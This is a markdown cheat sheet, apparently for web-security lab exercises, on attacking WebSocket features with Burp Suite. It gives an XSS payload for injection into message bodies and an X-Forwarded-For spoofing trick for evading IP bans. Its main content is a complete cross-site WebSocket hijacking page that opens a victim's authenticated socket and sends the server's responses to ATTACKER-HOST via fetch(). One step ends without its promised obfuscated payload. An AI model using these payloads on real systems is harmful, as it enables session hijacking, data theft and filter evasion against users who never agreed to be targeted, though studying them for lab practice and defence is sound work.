# WebSockets

Exercise the feature that opens the WebSocket, then read **Proxy → WebSockets history** to learn
the message shape (e.g. `{"message":"..."}`) and the handshake. Branch on whether the
attack runs in your own session or cross-site.

```
Same-site  → you drive your own authenticated socket through Burp
Cross-site → the victim's browser opens the socket (CSWSH)
```

## Same-site — inject into the message body

Right-click a message in WebSockets history → **Send to Repeater**. In the Repeater
WebSocket tab, edit the value in the body and **Send**:

```
{"message":"<img src=1 onerror='alert(1)'>"}
```

### blocked — tamper with the handshake to restore the connection

If the payload is filtered and the connection drops / you get banned, spoof your IP in the
handshake and resend an obfuscated payload:

1. In the Repeater WebSocket tab, **Reconnect** → edit the handshake and add a header:
   ```
   X-Forwarded-For: 1.1.1.1
   ```
   Reconnect to get a fresh, unbanned socket.
2. Send an obfuscated payload past the filter:

## Cross-site — CSWSH

Confirm the handshake authenticates on cookies alone with no CSRF token / no `Origin`
check (read the handshake in WebSockets history). Then host a page on the exploit server
that opens the socket from the victim and exfiltrates whatever the server sends back:

```html
<script>
    var ws = new WebSocket('wss://TARGET-HOST/PATH');
    ws.onopen = function() {
        ws.send('TRIGGER');                      // whatever makes the server return the data you want
    };
    ws.onmessage = function(event) {
        fetch('https://ATTACKER-HOST/exfil?d=' + encodeURIComponent(event.data));
    };
</script>
```

Deliver to the victim; read the exfiltrated data in the exploit-server access log (or
Collaborator). Swap `wss://TARGET-HOST/PATH`, the `ws.send(...)` trigger, and
`ATTACKER-HOST` to match the lab.
